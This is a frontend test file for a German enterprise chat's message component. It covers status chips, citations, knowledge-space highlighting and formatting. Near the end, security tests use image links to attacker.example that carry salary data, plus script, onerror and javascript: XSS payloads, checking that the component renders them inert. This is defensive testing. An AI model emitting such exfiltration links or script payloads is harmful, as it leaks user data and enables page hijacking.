// @vitest-environment jsdom
//
// Covers the agent-mode "status chips" rendered on a still-streaming
// assistant message (see message-bubble.tsx's own `AgentStatusChips`) —
// asserts the German chip label for each `UiAgentStatus.state`.
import { afterEach, describe, expect, it, vi } from 'vitest';
import { cleanup, fireEvent, render, screen } from '@testing-library/react';
import { MessageBubble } from '@/components/chat/message-bubble';
import type { UiAgentStatus, UiMessage } from '@/lib/chat-types';

function makeMessage(agentStatuses: UiAgentStatus[]): UiMessage {
  return {
    id: '1',
    role: 'assistant',
    content: 'Teilantwort …',
    streaming: true,
    sources: null,
    trace: null,
    error: null,
    viaFallback: false,
    slowResponse: false,
    progressLine: null,
    agentStatuses,
  };
}

describe('MessageBubble agent status chips', () => {
  afterEach(() => cleanup());

  it('renders a "fertig" chip for a complete subagent', () => {
    render(<MessageBubble message={makeMessage([{ agentId: 'it-support', agentName: 'IT Support', state: 'complete' }])} />);
    expect(screen.getByText('IT Support – fertig')).toBeTruthy();
  });

  it('renders a "teilweise" chip for a partial subagent', () => {
    render(<MessageBubble message={makeMessage([{ agentId: 'hr', agentName: 'HR', state: 'partial' }])} />);
    expect(screen.getByText('HR – teilweise')).toBeTruthy();
  });

  it('renders a "fehlgeschlagen" chip for a failed subagent', () => {
    render(<MessageBubble message={makeMessage([{ agentId: 'legal', agentName: 'Legal', state: 'failed' }])} />);
    expect(screen.getByText('Legal – fehlgeschlagen')).toBeTruthy();
  });

  it('renders all three states together, each with its own label', () => {
    render(
      <MessageBubble
        message={makeMessage([
          { agentId: 'it-support', agentName: 'IT Support', state: 'complete' },
          { agentId: 'hr', agentName: 'HR', state: 'partial' },
          { agentId: 'legal', agentName: 'Legal', state: 'failed' },
        ])}
      />
    );
    expect(screen.getByText('IT Support – fertig')).toBeTruthy();
    expect(screen.getByText('HR – teilweise')).toBeTruthy();
    expect(screen.getByText('Legal – fehlgeschlagen')).toBeTruthy();
  });
});

describe('MessageBubble clarification chips', () => {
  afterEach(cleanup);

  function clarifyMessage(): UiMessage {
    const base = makeMessage([]);
    return {
      ...base,
      streaming: false,
      content: 'Meinst du eines dieser Dokumente?',
      trace: {
        intent: 'knowledge',
        confidence: 0.9,
        needs_retrieval: true,
        needs_tool: false,
        retrieval: null,
        guard: { triggered: true, reason: 'clarify' },
        model: null,
        timings_ms: {},
        n8n: null,
        agent: null,
        clarification: {
          question: 'Meinst du eines dieser Dokumente?',
          options: [
            { label: 'Arbeitsvertrag', message: 'Frage? (Dokument: Arbeitsvertrag)', document_id: 'doc-1', collection: null },
            { label: 'Betriebsvereinbarung', message: 'Frage? (Dokument: Betriebsvereinbarung)', document_id: 'doc-2', collection: null },
          ],
        },
      } as unknown as UiMessage['trace'],
    };
  }

  it('renders one chip per option and sends the ready-made follow-up on click', () => {
    const sent: string[] = [];
    render(<MessageBubble message={clarifyMessage()} onClarifyOption={(text) => sent.push(text)} />);
    const group = screen.getByTestId('clarification-options');
    expect(group.querySelectorAll('button')).toHaveLength(2);
    (screen.getByRole('button', { name: 'Betriebsvereinbarung' }) as HTMLButtonElement).click();
    expect(sent).toEqual(['Frage? (Dokument: Betriebsvereinbarung)']);
  });

  it('renders no chips without a handler', () => {
    render(<MessageBubble message={clarifyMessage()} />);
    expect(screen.queryByTestId('clarification-options')).toBeNull();
  });

  it('renders intake answer options without document ids and no guard banner', () => {
    const base = clarifyMessage();
    const trace = base.trace as unknown as Record<string, unknown>;
    const message = {
      ...base,
      content: 'Um welche Beschäftigungsart geht es?',
      trace: {
        ...trace,
        guard: { triggered: true, reason: 'intake', topic: null },
        clarification: {
          question: 'Um welche Beschäftigungsart geht es?',
          options: [
            { label: 'Vollzeit', message: 'Vollzeit', document_id: null, collection: null },
            { label: 'Teilzeit', message: 'Teilzeit', document_id: null, collection: null },
          ],
        },
      } as unknown as UiMessage['trace'],
    };
    const sent: string[] = [];
    render(<MessageBubble message={message} onClarifyOption={(text) => sent.push(text)} />);
    expect(screen.getByRole('group', { name: 'Antwortmöglichkeiten' }).querySelectorAll('button')).toHaveLength(2);
    (screen.getByRole('button', { name: 'Teilzeit' }) as HTMLButtonElement).click();
    expect(sent).toEqual(['Teilzeit']);
    expect(screen.queryByText('Keine Belege gefunden.')).toBeNull();
  });
});

describe('MessageBubble answer notices', () => {
  afterEach(() => cleanup());

  const source = (documentId: string, notice: string | null) => ({
    source: 'confluence',
    document_id: documentId,
    chunk_id: 1,
    collection: 'intern',
    notice,
  });

  it('flags the answer once per distinct notice, even when sources are hidden', () => {
    const message: UiMessage = {
      ...makeMessage([]),
      streaming: false,
      sources: [source('a', 'Nur intern'), source('b', 'Nur intern'), source('c', null)] as UiMessage['sources'],
    };
    render(<MessageBubble message={message} showSources={false} />);
    expect(screen.getByTestId('answer-notices').textContent).toBe('Nur intern');
  });

  it('shows no flag without a notice', () => {
    const message: UiMessage = { ...makeMessage([]), streaming: false, sources: [source('a', null)] as UiMessage['sources'] };
    render(<MessageBubble message={message} />);
    expect(screen.queryByTestId('answer-notices')).toBeNull();
  });
});

describe('MessageBubble knowledge spaces and citations', () => {
  afterEach(() => cleanup());

  const cited = (documentId: string, collection: string, ref: number, notice: string | null = null) => ({
    source: 'confluence',
    original_filename: `${documentId}.pdf`,
    document_id: documentId,
    chunk_id: 1,
    collection,
    notice,
    ref,
  });

  const answer = (content: string, sources: unknown[]): UiMessage => ({
    ...makeMessage([]),
    streaming: false,
    content,
    sources: sources as UiMessage['sources'],
  });

  it('puts the notice below the answer text', () => {
    const { container } = render(<MessageBubble message={answer('Antwort [1].', [cited('a', 'intern', 1, 'Nur intern')])} />);
    const text = container.querySelector('.prose-chat')!;
    const notice = screen.getByTestId('answer-notices');
    expect(text.compareDocumentPosition(notice) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
  });

  it('colours the passages of an answer mixing knowledge spaces and names the spaces', () => {
    const { container } = render(
      <MessageBubble message={answer('Erstens gilt A [1]. Zweitens gilt B [2][3].', [cited('a', 'hr', 1), cited('b', 'it', 2), cited('c', 'hr', 3)])} />
    );
    const passages = [...container.querySelectorAll('.cite-passage')];
    expect(passages.map((passage) => passage.textContent)).toEqual(['Erstens gilt A ', '. Zweitens gilt B ']);
    expect(passages.map((passage) => passage.getAttribute('data-mixed'))).toEqual(['true', 'true']);
    expect((passages[0] as HTMLElement).style.getPropertyValue('--space')).toBe('var(--space-1)');
    expect((passages[1] as HTMLElement).style.getPropertyValue('--space')).toBe('var(--space-2)');
    expect([...container.querySelectorAll('.cite-marker')].map((marker) => marker.textContent)).toEqual(['1', '2', '3']);
    expect(screen.getByTestId('answer-spaces').textContent).toContain('hr');
    expect(screen.getByTestId('answer-spaces').textContent).toContain('it');
  });

  it('does not colour an answer from a single knowledge space, but names it', () => {
    const { container } = render(<MessageBubble message={answer('Nur A [1].', [cited('a', 'hr', 1)])} />);
    expect(container.querySelector('.cite-passage')?.getAttribute('data-mixed')).toBe('false');
    const chip = container.querySelector('.space-chip') as HTMLElement;
    expect(chip.textContent).toBe('hr');
    expect(chip.style.getPropertyValue('--space')).toBe('');
    expect(screen.getByTestId('answer-spaces').textContent).toContain('Wissensbereich');
  });

  it('does not list the legacy "no collection" bucket on its own', () => {
    render(<MessageBubble message={answer('Nur A [1].', [cited('a', null as unknown as string, 1)])} />);
    expect(screen.queryByTestId('answer-spaces')).toBeNull();
  });

  const chipStates = (container: HTMLElement) =>
    [...container.querySelectorAll('.space-chip')].map((chip) => [chip.textContent, chip.getAttribute('data-active')]);

  it('lights up the knowledge space of the passage the reader points at', () => {
    const { container } = render(
      <MessageBubble message={answer('Erstens gilt A [1]. Zweitens gilt B [2].', [cited('a', 'hr', 1), cited('b', 'it', 2)])} />
    );
    const passages = container.querySelectorAll('.cite-passage');
    fireEvent.mouseEnter(passages[1]);
    expect(chipStates(container)).toEqual([['hr', 'false'], ['it', 'true']]);
    expect([...passages].map((passage) => passage.getAttribute('data-active'))).toEqual(['false', 'true']);
    expect([...container.querySelectorAll('.cite-marker')].map((marker) => marker.getAttribute('data-active'))).toEqual(['false', 'true']);
    fireEvent.mouseLeave(passages[1]);
    expect(chipStates(container)).toEqual([['hr', 'false'], ['it', 'false']]);
  });

  it('lights up every knowledge space a passage draws on', () => {
    const { container } = render(
      <MessageBubble
        message={answer('A und B gelten beide [1][2]. C gilt [3].', [cited('a', 'hr', 1), cited('b', 'it', 2), cited('c', 'recht', 3)])}
      />
    );
    fireEvent.mouseEnter(container.querySelectorAll('.cite-passage')[0]);
    expect(chipStates(container)).toEqual([['hr', 'true'], ['it', 'true'], ['recht', 'false']]);
  });

  it('lights up the single knowledge space while the reader points at the text', () => {
    const { container } = render(<MessageBubble message={answer('Nur A [1].', [cited('a', 'hr', 1)])} />);
    fireEvent.mouseEnter(container.querySelector('.cite-passage')!);
    expect(chipStates(container)).toEqual([['hr', 'true']]);
  });

  it('marks the passages of the knowledge space the reader points at', () => {
    const { container } = render(
      <MessageBubble message={answer('A [1]. B [2]. C [3].', [cited('a', 'hr', 1), cited('b', 'it', 2), cited('c', 'hr', 3)])} />
    );
    fireEvent.mouseEnter(container.querySelectorAll('.space-chip')[0]);
    expect([...container.querySelectorAll('.cite-passage')].map((passage) => passage.getAttribute('data-active'))).toEqual([
      'true',
      'false',
      'true',
    ]);
  });

  it('leaves markers without a cited source as plain text', () => {
    const { container } = render(<MessageBubble message={answer('Fakt [7].', [{ ...cited('a', 'hr', 1), ref: null }])} />);
    expect(container.querySelector('.cite-marker')).toBeNull();
    expect(container.querySelector('.prose-chat')?.textContent).toBe('Fakt [7].');
  });

  it('marks the passages a hovered source backs', () => {
    const { container } = render(
      <MessageBubble message={answer('A [1]. B [2].', [cited('a', 'hr', 1), cited('b', 'it', 2)])} />
    );
    fireEvent.click(screen.getByRole('button', { expanded: false }));
    const card = container.querySelectorAll('.source-card')[1];
    fireEvent.mouseEnter(card);
    const passages = [...container.querySelectorAll('.cite-passage')];
    expect(passages.map((passage) => passage.getAttribute('data-active'))).toEqual(['false', 'true']);
    expect(card.getAttribute('data-active')).toBe('true');
    fireEvent.mouseLeave(card);
    expect(container.querySelector('.cite-passage[data-active="true"]')).toBeNull();
  });

  const passageTexts = (container: HTMLElement) => [...container.querySelectorAll('.cite-passage')].map((passage) => passage.textContent);
  const markerTexts = (container: HTMLElement) => [...container.querySelectorAll('.cite-marker')].map((marker) => marker.textContent);

  it.each([
    ['German "[Quelle N]"', 'Erstens A [Quelle 1]. Zweitens B [Quelle 2].'],
    ['full-width brackets', 'Erstens A 【1】. Zweitens B 【2】.'],
    ['markdown links', 'Erstens A [1](https://x.example/a). Zweitens B [2](https://x.example/b).'],
    ['link reference definitions', 'Erstens A [1]. Zweitens B [2].\n\n[1]: https://x.example/a\n[2]: https://x.example/b'],
  ])('marks citations written as %s', (_label, content) => {
    const { container } = render(<MessageBubble message={answer(content, [cited('a', 'hr', 1), cited('b', 'it', 2)])} />);
    expect(passageTexts(container)).toEqual(['Erstens A ', '. Zweitens B ']);
    expect(markerTexts(container)).toEqual(['1', '2']);
    expect(container.querySelector('.prose-chat a')).toBeNull();
  });

  it('keeps footnotes and mail links as links', () => {
    const { container } = render(
      <MessageBubble message={answer('A gilt[^2] und B [1]. Mail [2](mailto:a@example.org).\n\n[^2]: Fußnote', [cited('a', 'hr', 1), cited('b', 'it', 2)])} />
    );
    expect(markerTexts(container)).toEqual(['1']);
    expect(container.querySelector('a[data-footnote-ref]')?.textContent).toBe('1');
    expect(container.querySelector('a[href="mailto:a@example.org"]')?.textContent).toBe('2');
  });

  it('ends a passage at a marker inside bold text and marks it on hover', () => {
    const { container } = render(
      <MessageBubble message={answer('Vorab **wichtig ist A [1]** und dann B [2].', [cited('a', 'hr', 1), cited('b', 'it', 2)])} />
    );
    expect(passageTexts(container)).toEqual(['Vorab wichtig ist A ', ' und dann B ']);
    expect(container.querySelector('.cite-passage strong')?.textContent).toBe('wichtig ist A ');
    fireEvent.click(screen.getByRole('button', { expanded: false }));
    fireEvent.mouseEnter(container.querySelectorAll('.source-card')[0]);
    const passages = [...container.querySelectorAll('.cite-passage')];
    expect(passages.map((passage) => passage.getAttribute('data-active'))).toEqual(['true', 'false']);
  });

  it('marks only the badges in a source list the model wrote', () => {
    const { container } = render(
      <MessageBubble message={answer('Antwort A [1].\n\n**Quellen:**\n\n[1] a.pdf\n[2] b.pdf', [cited('a', 'hr', 1), cited('b', 'it', 2)])} />
    );
    const details = container.querySelector('details.chat-answer-sources')!;
    expect(details.querySelector('.cite-passage')).toBeNull();
    expect(markerTexts(details as HTMLElement)).toEqual(['1', '2']);
    expect(passageTexts(container)).toEqual(['Antwort A ']);
  });
});

describe('MessageBubble answer formatting', () => {
  afterEach(() => cleanup());

  const html = (content: string) => {
    const { container } = render(<MessageBubble message={{ ...makeMessage([]), streaming: false, content }} />);
    return container.querySelector('.prose-chat')!.innerHTML;
  };

  it('keeps the line breaks the model wrote', () => {
    expect(html('Adresse:\nMusterstraße 1\n12345 Musterstadt')).toBe('<p>Adresse:<br>\nMusterstraße 1<br>\n12345 Musterstadt</p>');
  });

  it('renders "•" bullets as a list', () => {
    expect(html('Folgendes gilt:\n• Punkt eins\n• Punkt zwei')).toContain('<ul>\n<li>Punkt eins</li>\n<li>Punkt zwei</li>\n</ul>');
  });

  it('turns a <br> in a table cell into a line break instead of dropping it', () => {
    expect(html('| A | B |\n|---|---|\n| x<br>y | 2 |')).toContain('<td>x<br>\ny</td>');
  });

  it('leaves code blocks alone', () => {
    expect(html('```\n• kein Punkt\nzweite Zeile\n```')).toContain('<code>• kein Punkt\nzweite Zeile\n</code>');
  });
});

describe('MessageBubble model-written source list', () => {
  afterEach(() => cleanup());

  it('collapses a "Quellen" section the answer ends with', () => {
    const message: UiMessage = {
      ...makeMessage([]),
      streaming: false,
      content: 'Die Heilfürsorge trägt der Dienstherr.\n\n**Quellen**\n\n- [source 1] Handbuch (evidence: handbuch.pdf)',
    };
    const { container } = render(<MessageBubble message={message} />);
    const details = container.querySelector('details.chat-answer-sources') as HTMLDetailsElement;
    expect(details).not.toBeNull();
    expect(details.open).toBe(false);
    expect(details.querySelector('summary')?.textContent).toBe('Quellen');
    expect(details.textContent).toContain('handbuch.pdf');
    expect(screen.getByText('Die Heilfürsorge trägt der Dienstherr.').closest('details')).toBeNull();
  });

  it('leaves an answer without a source section unchanged', () => {
    const message: UiMessage = { ...makeMessage([]), streaming: false, content: 'Nur Text.' };
    const { container } = render(<MessageBubble message={message} />);
    expect(container.querySelector('details')).toBeNull();
  });
});

describe('MessageBubble answer images', () => {
  afterEach(() => cleanup());
  const artifact = '/api/v1/portal/releases/3f2a9c1e-7b4d-4e8a-9c2f-1a2b3c4d5e6f/artifacts/diagramm.png';

  function renderAnswer(content: string) {
    return render(<MessageBubble message={{ ...makeMessage([]), content, streaming: false }} />);
  }

  it('never loads an external image from an answer; it becomes a link without referrer', () => {
    const { container } = renderAnswer('Ergebnis ![x](https://attacker.example/p.gif?d=Gehalt%20Meier)');
    expect(container.querySelector('img')).toBeNull();
    const link = screen.getByRole('link', { name: 'x' });
    expect(link.getAttribute('href')).toBe('https://attacker.example/p.gif?d=Gehalt%20Meier');
    expect(link.getAttribute('rel')).toBe('noopener noreferrer');
  });

  it('blocks reference-style images, raw HTML and srcset alike', () => {
    const { container } = renderAnswer(
      '![a][1] ![b] <img src="https://attacker.example/h.gif"> <picture><source srcset="https://attacker.example/s.gif"></picture>\n\n' +
        '[1]: https://attacker.example/r.gif\n[b]: https://attacker.example/b.gif',
    );
    expect(container.querySelector('img, source, picture')).toBeNull();
    expect(container.innerHTML).not.toMatch(/src="https:\/\/attacker/);
  });

  it('shows a release artifact through the same-origin proxy', () => {
    const { container } = renderAnswer(`![Diagramm](https://ingest.example${artifact}) ![d](${artifact})`);
    const images = [...container.querySelectorAll('img')].map((img) => img.getAttribute('src'));
    expect(images).toEqual(['/api/portal-artifacts/3f2a9c1e-7b4d-4e8a-9c2f-1a2b3c4d5e6f/diagramm.png', '/api/portal-artifacts/3f2a9c1e-7b4d-4e8a-9c2f-1a2b3c4d5e6f/diagramm.png']);
  });
});

describe('MessageBubble script injection in answers', () => {
  afterEach(() => {
    cleanup();
    vi.restoreAllMocks();
  });

  function renderAnswer(content: string) {
    return render(<MessageBubble message={{ ...makeMessage([]), content, streaming: false }} />);
  }

  function elementsWithEventHandlers(root: Element): Element[] {
    return [root, ...root.querySelectorAll('*')].filter((el) =>
      [...el.attributes].some((attr) => attr.name.toLowerCase().startsWith('on')),
    );
  }

  it('renders a raw <script> as inert text, never as a script element', () => {
    const alertSpy = vi.spyOn(window, 'alert').mockImplementation(() => {});
    const { container } = renderAnswer('Vorher <script>alert(1)</script> nachher');
    expect(container.querySelector('script')).toBeNull();
    expect(alertSpy).not.toHaveBeenCalled();
    expect(container.textContent).toContain('Vorher');
  });

  it('drops an <img onerror> entirely: no image, no on* attribute anywhere', () => {
    const alertSpy = vi.spyOn(window, 'alert').mockImplementation(() => {});
    const { container } = renderAnswer('Bild <img src=x onerror=alert(1)> hier');
    expect(container.querySelector('img')).toBeNull();
    expect(elementsWithEventHandlers(container)).toEqual([]);
    expect(alertSpy).not.toHaveBeenCalled();
  });

  it('never renders a javascript: link', () => {
    const { container } = renderAnswer('[x](javascript:alert(1)) und [y](JavaScript:alert(2))');
    const hrefs = [...container.querySelectorAll('a')].map((a) => (a.getAttribute('href') ?? '').trim().toLowerCase());
    expect(hrefs.filter((href) => href.startsWith('javascript:'))).toEqual([]);
    expect(container.querySelector('a[href^="javascript:" i]')).toBeNull();
  });
});

describe('MessageBubble follow-ups', () => {
  afterEach(cleanup);

  const OPEN_QUESTION = 'Wer muss die Kündigung unterschreiben?';
  const FOLLOW_UPS = ['Gilt die Frist auch für Teilzeitkräfte?', 'Ab wann läuft die Probezeit?'];

  // The answer covers two of three parts of the question; a trace stored
  // before Runtime stopped filling `open_questions` still names the third.
  function answeredTwoOfThree(overrides: Partial<UiMessage> = {}): UiMessage {
    return {
      ...makeMessage([]),
      streaming: false,
      content: 'Die Kündigungsfrist beträgt drei Monate [1]. In der Probezeit gilt eine Frist von zwei Wochen [1].',
      trace: {
        intent: 'knowledge',
        confidence: 0.9,
        needs_retrieval: true,
        needs_tool: false,
        retrieval: null,
        guard: null,
        model: 'fake-chat',
        router_mode: 'rules',
        timings_ms: {},
        n8n: null,
        agent: null,
        suggestions: { follow_ups: FOLLOW_UPS, open_questions: [OPEN_QUESTION] },
      },
      ...overrides,
    };
  }

  it('never shows open questions or Weitersuchen, not even from a stored trace that has them', () => {
    render(<MessageBubble message={answeredTwoOfThree()} isLatestAnswer onFollowUp={vi.fn()} />);
    expect(screen.getByTestId('follow-up-suggestions')).toBeTruthy();
    expect(screen.queryByTestId('open-questions')).toBeNull();
    expect(screen.queryByText(OPEN_QUESTION, { exact: false })).toBeNull();
    expect(screen.queryByRole('button', { name: 'Weitersuchen' })).toBeNull();
  });

  it('renders the follow-up questions as chips that send the question', () => {
    const sent: string[] = [];
    render(<MessageBubble message={answeredTwoOfThree()} isLatestAnswer onFollowUp={(text) => sent.push(text)} />);
    const group = screen.getByTestId('follow-up-suggestions');
    expect(group.querySelectorAll('button')).toHaveLength(2);
    fireEvent.click(screen.getByRole('button', { name: FOLLOW_UPS[1] }));
    expect(sent).toEqual([FOLLOW_UPS[1]]);
  });

  it('shows nothing on an older answer, while streaming, without handlers or without suggestions', () => {
    const handlers = { onFollowUp: vi.fn() };
    const { rerender } = render(<MessageBubble message={answeredTwoOfThree()} {...handlers} />);
    expect(screen.queryByTestId('follow-up-suggestions')).toBeNull();

    rerender(<MessageBubble message={answeredTwoOfThree({ streaming: true })} isLatestAnswer {...handlers} />);
    expect(screen.queryByTestId('follow-up-suggestions')).toBeNull();

    rerender(<MessageBubble message={answeredTwoOfThree()} isLatestAnswer />);
    expect(screen.queryByTestId('follow-up-suggestions')).toBeNull();

    // A trace stored before this field existed.
    const old = answeredTwoOfThree();
    const legacyTrace = { ...old.trace! };
    delete legacyTrace.suggestions;
    rerender(<MessageBubble message={{ ...old, trace: legacyTrace }} isLatestAnswer {...handlers} />);
    expect(screen.queryByTestId('follow-up-suggestions')).toBeNull();
  });
});

describe('MessageBubble evidence badge', () => {
  afterEach(() => cleanup());

  function answer(sources: UiMessage['sources']): UiMessage {
    return { ...makeMessage([]), content: 'Ich habe Zugriff auf Beihilfe und Tierversicherung.', streaming: false, sources };
  }
  const source = {
    source: '', original_filename: 'aws-eks-faq.md', page_start: null, page_end: null, document_version: 2,
    document_id: 'eks', chunk_id: 1, score: 0.4, collection: 'claude-wissen',
  };

  it('does not claim evidence for sources the answer cites none of', () => {
    render(<MessageBubble message={answer([{ ...source, uncited: true }, { ...source, chunk_id: 2, uncited: true }])} />);
    expect(screen.queryByText(/Belegt durch/)).toBeNull();
    expect(screen.getByText('1 Quelle durchsucht, nicht zitiert')).toBeTruthy();
  });

  it('names no knowledge spaces for uncited sources but keeps their notice', () => {
    render(
      <MessageBubble
        message={answer([
          { ...source, uncited: true },
          { ...source, document_id: 'tier', collection: 'tierversicherung', uncited: true, notice: 'Nur intern' },
        ])}
      />
    );
    expect(screen.queryByTestId('answer-spaces')).toBeNull();
    expect(screen.getByText('Nur intern')).toBeTruthy();
  });

  it('leaves out the space of a section that cites none of its sources, but keeps its notice', () => {
    render(
      <MessageBubble
        message={answer([
          { ...source, ref: 1 },
          { ...source, document_id: 'tier', collection: 'tierversicherung', uncited: true, notice: 'Nur intern' },
        ])}
      />
    );
    expect(screen.getByText('Belegt durch 1 Quelle')).toBeTruthy();
    const spaces = screen.getByTestId('answer-spaces').textContent;
    expect(spaces).toContain('claude-wissen');
    expect(spaces).not.toContain('tierversicherung');
    expect(screen.getByText('Nur intern')).toBeTruthy();
  });

  it('still reads as backed by its sources when the answer cites them', () => {
    render(<MessageBubble message={answer([{ ...source, ref: 1 }])} />);
    expect(screen.getByText('Belegt durch 1 Quelle')).toBeTruthy();
  });
});
